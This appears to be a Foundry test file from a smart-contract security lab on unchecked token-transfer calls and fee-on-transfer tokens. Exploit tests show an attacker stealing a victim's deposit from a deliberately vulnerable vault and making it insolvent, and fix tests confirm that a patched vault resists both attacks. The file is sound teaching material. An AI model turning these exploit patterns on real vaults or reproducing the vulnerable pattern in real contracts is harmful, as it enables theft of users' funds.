// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import {Test} from "forge-std/Test.sol";
import {IERC20} from "../../src/common/IERC20.sol";
import {MockERC20} from "../../src/common/MockERC20.sol";
import {FeeOnTransferToken} from "../../src/common/FeeOnTransferToken.sol";
import {NoRevertToken} from "../../src/common/NoRevertToken.sol";
import {SafeTransferLib} from "../../src/common/SafeTransferLib.sol";
import {VulnerableTokenVault} from "../../src/06-unchecked-call-fot/VulnerableTokenVault.sol";
import {FixedTokenVault} from "../../src/06-unchecked-call-fot/FixedTokenVault.sol";

interface ITokenVault {
    function deposit(uint256 amount) external;
    function withdraw(uint256 amount) external;
    function balanceOf(address) external view returns (uint256);
}

contract SafeTransferHarness {
    function doTransfer(address token, address to, uint256 amount) external {
        SafeTransferLib.safeTransfer(token, to, amount);
    }
}

contract UncheckedCallFoTTest is Test {
    address internal victim = makeAddr("victim");
    address internal attacker = makeAddr("attacker");

    function _deposit(address token, address vault, address user, uint256 amount) internal {
        vm.startPrank(user);
        IERC20(token).approve(vault, amount);
        ITokenVault(vault).deposit(amount);
        vm.stopPrank();
    }

    // ---------------------------------------------------------------- vulnerable

    function test_exploit_uncheckedCall_freeCredit() public {
        MockERC20 token = new MockERC20("Token", "TKN", 18);
        VulnerableTokenVault vault = new VulnerableTokenVault(token);
        token.mint(victim, 1_000 ether);
        _deposit(address(token), address(vault), victim, 1_000 ether);

        // Attacker has 0 tokens and no approval. transferFrom reverts inside the low-level
        // call, success=false is ignored, and the attacker is credited anyway.
        vm.startPrank(attacker);
        vault.deposit(1_000 ether);
        vault.withdraw(1_000 ether);
        vm.stopPrank();

        assertEq(token.balanceOf(attacker), 1_000 ether, "attacker stole the victim's deposit");
        assertEq(token.balanceOf(address(vault)), 0);
        assertEq(vault.balanceOf(victim), 1_000 ether, "victim's credit is unbacked");
    }

    function test_exploit_uncheckedCall_returnFalseToken() public {
        NoRevertToken token = new NoRevertToken();
        VulnerableTokenVault vault = new VulnerableTokenVault(IERC20(address(token)));
        token.mint(victim, 1_000 ether);
        _deposit(address(token), address(vault), victim, 1_000 ether);

        vm.prank(attacker);
        vault.deposit(1_000 ether); // transferFrom returns false; ignored
        assertEq(vault.balanceOf(attacker), 1_000 ether);
    }

    function test_exploit_feeOnTransfer_insolvency() public {
        FeeOnTransferToken token = new FeeOnTransferToken(1_000); // 10% fee
        VulnerableTokenVault vault = new VulnerableTokenVault(token);
        token.mint(victim, 1_000 ether);
        token.mint(attacker, 1_000 ether);

        _deposit(address(token), address(vault), victim, 1_000 ether); // vault gets 900, credits 1000
        _deposit(address(token), address(vault), attacker, 1_000 ether); // vault gets 900, credits 1000

        assertEq(token.balanceOf(address(vault)), 1_800 ether);
        assertEq(vault.totalCredited(), 2_000 ether, "invariant broken: credits > holdings");

        // First to withdraw is paid in full from other users' money...
        vm.prank(attacker);
        vault.withdraw(1_000 ether);
        // ...and the last user cannot exit.
        vm.prank(victim);
        vm.expectRevert();
        vault.withdraw(1_000 ether);
    }

    // ---------------------------------------------------------------- fixed

    function test_fix_failedTransferReverts() public {
        MockERC20 token = new MockERC20("Token", "TKN", 18);
        FixedTokenVault vault = new FixedTokenVault(token);
        vm.prank(attacker);
        vm.expectRevert(SafeTransferLib.SafeTransferFailed.selector);
        vault.deposit(1_000 ether);
    }

    function test_fix_returnFalseTokenReverts() public {
        NoRevertToken token = new NoRevertToken();
        FixedTokenVault vault = new FixedTokenVault(IERC20(address(token)));
        vm.prank(attacker);
        vm.expectRevert(SafeTransferLib.SafeTransferFailed.selector);
        vault.deposit(1_000 ether);
    }

    function test_fix_noCodeTokenReverts() public {
        // A low-level call to an address without code "succeeds" with empty return data -
        // the classic way a naive safeTransfer accepts a non-existent token. Here the vault's
        // balance read (and SafeTransferLib's code-length check) both reject it.
        FixedTokenVault vault = new FixedTokenVault(IERC20(makeAddr("eoa-not-a-token")));
        vm.expectRevert();
        vault.deposit(1);
    }

    function test_fix_safeTransferLib_rejectsNoCodeAddress() public {
        SafeTransferHarness h = new SafeTransferHarness();
        // Without the code-length check this would "succeed": call() to an EOA returns true.
        vm.expectRevert(SafeTransferLib.SafeTransferFailed.selector);
        h.doTransfer(makeAddr("eoa-not-a-token"), attacker, 1);
    }

    function test_fix_feeOnTransfer_creditsActualAndStaysSolvent() public {
        FeeOnTransferToken token = new FeeOnTransferToken(1_000);
        FixedTokenVault vault = new FixedTokenVault(token);
        token.mint(victim, 1_000 ether);
        token.mint(attacker, 1_000 ether);
        _deposit(address(token), address(vault), victim, 1_000 ether);
        _deposit(address(token), address(vault), attacker, 1_000 ether);

        assertEq(vault.balanceOf(victim), 900 ether, "credited what arrived");
        assertEq(vault.totalCredited(), token.balanceOf(address(vault)));

        vm.prank(attacker);
        vault.withdraw(900 ether);
        vm.prank(victim);
        vault.withdraw(900 ether); // last user exits fine
        assertEq(token.balanceOf(address(vault)), 0);
    }
}
